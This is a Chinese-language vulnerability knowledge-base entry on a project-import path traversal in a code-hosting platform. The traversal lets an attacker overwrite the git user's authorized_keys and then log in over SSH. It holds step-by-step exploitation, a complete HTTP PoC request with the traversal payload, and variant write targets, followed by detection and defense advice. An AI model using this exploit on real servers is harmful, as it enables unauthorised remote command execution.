---
id: web-generic-project-import-path-param-traversal-authorized-keys-rce
title: 代码托管平台项目导入 path 参数路径遍历任意文件写入：上传的导出文件内容被复制到任意路径，覆盖 git 用户 authorized_keys 换入攻击者公钥后 SSH 登录执行命令
type: scenario
domain: web
path: web/generic
technique: project-import-path-param-traversal-authorized-keys-rce
tags:
- web
- path-traversal
- arbitrary-file-write
- authorized-keys
- ssh
- rce
- import
- code-hosting
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
affected_versions: 某代码托管平台社区版/企业版 8.9.0–9.5.10、10.0.0–10.1.5、10.2.0–10.2.5、10.3.0–10.3.3（原文标记；10.3.4 修复）
verification:
  verified_by: verifier-V1457
  verified_at: '2026-12-21T05:17:34+08:00'
  notes: 已对照原文全文与img/01.png核对：GitlabProjectsImportService 的 tmp_filename="#{SecureRandom.hex}_#{params[:path]}" 未过滤拼接、FileUtils.copy_entry(file.path, import_upload_path) 任意内容写入、默认 /var/opt/gitlab/ 下 git 用户 authorized_keys 覆盖换公钥、POST /import/gitlab_project multipart 数据包、uid=998(git) 均与原文一致；影响版本区间 8.9.0–9.5.10/10.0.0–10.1.5/10.2.0–10.2.5/10.3.0–10.3.3 为原文『影响版本』逐行所列，10.3.4 依据原文参考链接（10.3.4 发布说明）标注；dedup top 为自身，同 sink 候选 web-generic-gitlab-import-symlink-newline-file-overwrite-authorized-keys 为 related（cos 0.898），根因（tar 软链接+换行文件名 vs path 参数路径遍历）、前置（需任意文件读 vs 无需）、载荷（改 command= 后门 vs 直接覆盖 authorized_keys 公钥）、修复版本（11.0.4/10.8.6/10.7.7 vs 10.3.4）均不同，force 新增理由成立；dup-scan 无本篇 pair；已删去正文一处原文未支持的修复机制表述。未验证点：未复跑漏洞环境；原文未给 CVE 编号。
url: /docs/web/generic/web-generic-project-import-path-param-traversal-authorized-keys-rce/
draft: false
kb_aliases:
- 项目导入 path 参数路径遍历
- import_upload_path 任意文件写入
- 项目导入任意文件覆盖 authorized_keys
- 代码托管平台导入 RCE
- project import path traversal RCE
- tmp_filename 路径遍历
- 导入接口任意文件写入
- import project authorized_keys
---

## 一句话结论

某 Git 代码托管平台的项目导入（import project）服务把表单参数 `path`（项目路径）未经清洗拼进上传文件落盘路径（`tmp_filename = "#{SecureRandom.hex}_#{params[:path]}"` → `import_upload_path`），再用 `FileUtils.copy_entry(file.path, import_upload_path)` 把上传的「项目导出文件」原样复制过去——路径可控且内容不限，构成任意文件写入。拥有 import project 权限的普通账户即可把 `path` 改成 `ssh/../../../../…/var/opt/gitlab/.ssh/authorized_keys`，让上传的 SSH 公钥覆盖进 git 用户的 authorized_keys；随后用对应私钥以 git 用户 SSH 登录服务器，获得命令执行。

## 原理

- **处理链（原文给出的服务代码，`app/services/projects/…_project_import_service.rb`）**：`execute` 依次执行 `FileUtils.mkdir_p(File.dirname(import_upload_path))` → `FileUtils.copy_entry(file.path, import_upload_path)` → `ProjectCreator.new(params[:namespace_id], current_user, import_upload_path, params[:path]).execute`。
- **路径注入点**：`tmp_filename` 为 `"#{SecureRandom.hex}_#{params[:path]}"`，即上传文件最终路径 = 上传目录 + 随机 hex 前缀 + `path` 参数；`params[:path]` 未过滤，可带 `../` 造成目录遍历。`FileUtils.mkdir_p(File.dirname(import_upload_path))` 会先建目录：`path` 以 `ssh/` 开头时先建出 `<hex>_ssh` 目录，`..` 穿越即从该目录一路向上。
- **内容不限**：`copy_entry` 复制的是用户上传的「项目导出文件」的原始字节，内容完全由攻击者决定——直接上传自己的 `id_rsa.pub` 公钥文件即可。
- **落点为什么有效**：平台安装时默认创建并启用 `git` 系统账户，其家目录位于默认安装目录 `/var/opt/gitlab/` 下；把公钥写进 `/var/opt/gitlab/.ssh/authorized_keys` 后，攻击者即可用对应私钥以 `git` 身份 SSH 登录（原文演示 `id` 输出 `uid=998(git)`），达成命令执行。
- **前提与副作用**：需要平台账户且拥有 import project 权限（普通用户即可）；写入会**覆盖**目标文件原有内容（原文特别提醒会覆盖原 git 用户的 authorized_keys，生产环境需谨慎）。

## 触发条件

- 平台版本位于受影响区间（原文标记）：社区版/企业版 8.9.0–9.5.10、10.0.0–10.1.5、10.2.0–10.2.5、10.3.0–10.3.3（10.3.4 修复）。
- 攻击者拥有可登录账户且具备 import project 权限。
- 平台存在默认 `git` 用户且家目录位于默认安装目录（`/var/opt/gitlab/`）；安装时改过路径则需相应调整 `path`。
- 攻击者能通过导入表单上传任意内容的文件（公钥文件即可）。

## 利用步骤

1. 确认版本：访问 `<target>/help` 查看是否属于受影响版本。
2. 本地 `ssh-keygen` 生成 RSA 密钥对（公钥作写入内容，私钥用于登录）。
3. 登录平台 → 新建项目 → Import project → 选择平台的 GitLab Import 导入方式 → 上传前面生成的公钥文件（如 `id_rsa.pub`）作为「导出包」；表单 URL 形如 `<target>/import/gitlab_project/new?namespace_id=2&path=`（页面 Project name 填 `ssh`，使 `path` 以 `ssh/` 开头）。
4. 点击 Import project，用抓包代理拦截请求，把 `path` 字段改为 `ssh/../../../../../../../../../var/opt/gitlab/.ssh/authorized_keys`。
5. 放行请求（`POST /import/gitlab_project`，multipart 含 `namespace_id`、`path`、`file=id_rsa.pub`、`authenticity_token`），公钥被覆盖写入 git 用户的 authorized_keys。
6. `ssh -i id_rsa git@<target> -p 2222`（原文 Docker 演示把容器 22 映射到 2222），登录后 `id` 确认 `uid=998(git)`，得到命令执行。

## PoC

原文给出的数据包（整理，CSRF token 略）：

```http
POST /import/gitlab_project HTTP/1.1
Host: <target>
Content-Type: multipart/form-data; boundary=---------------------------20787582420424

-----------------------------20787582420424
Content-Disposition: form-data; name="authenticity_token"

<csrf token>
-----------------------------20787582420424
Content-Disposition: form-data; name="namespace_id"

2
-----------------------------20787582420424
Content-Disposition: form-data; name="path"

ssh/../../../../../../../../../var/opt/gitlab/.ssh/authorized_keys
-----------------------------20787582420424
Content-Disposition: form-data; name="file"; filename="id_rsa.pub"
Content-Type: application/vnd.ms-publisher

ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQ... <攻击者公钥>
-----------------------------20787582420424--
```

复现环境：官方容器镜像的 10.2.4 社区版（`docker run … -p 80:80 -p 443:443 -p 2222:22 …`，`external_url` 指向靶机 IP 后 `reconfigure`），首次访问设管理员密码并另建普通用户。

复现失败排查（原文 FAQ）：① 先访问 `<target>/help` 核对版本；② 若安装时改了默认目录，`path` 里的 `/var/opt/gitlab/` 换成实际 git 用户家目录。

## 变体与关联

- 关联（同平台项目导入、同类落点）：[[web-generic-gitlab-import-symlink-newline-file-overwrite-authorized-keys]]（软链接 + 换行文件名 tar 解压实现任意文件覆盖、改 authorized_keys 的 `command=` 做 push/pull 后门）、[[web-generic-gitlab-cve-2016-9086-import-symlink-arbitrary-file-read]]（导入软链接任意文件读取）。
- 变体：`path` 的穿越目标可换成其他可写、可被服务消费的路径（如计划任务、服务配置、hooks 脚本、`.ssh/authorized_keys` 之外的用户家目录）；上传内容也可换成任何文本/脚本。
- 边界：需要 import project 权限；会覆盖目标文件（非追加）；默认 git 用户家目录路径随安装配置而变；原文参考链接指向 10.3.4 发布说明（据此视为修复版本），未展开修复细节与 commit。原文未给出 CVE 编号。

## 检测与防御

- 检测：审计导入接口请求日志中 `path` 参数含 `../`、绝对路径或指向 `.ssh/authorized_keys` 的取值；关注 `/import/…_project` 的 `path` 与 `file` 同现且文件内容为 `ssh-rsa`/`ssh-ed25519` 公钥的请求；比对 git 用户 `~/.ssh/authorized_keys` 是否出现未知公钥及文件 mtime 异常变化；检查导入上传目录下是否存在异常的 `<hex>_<name>` 目录。
- 防御：升级到 10.3.4 及以上（原文参考版本说明链接）；对 `path` 做白名单（仅允许项目路径字符、拒绝 `..`/绝对路径）并对拼接后的最终路径做 `realpath` 前缀校验；限制 import project 权限或关闭非必要导入；对 git 用户 `authorized_keys` 做完整性监控与只读保护。
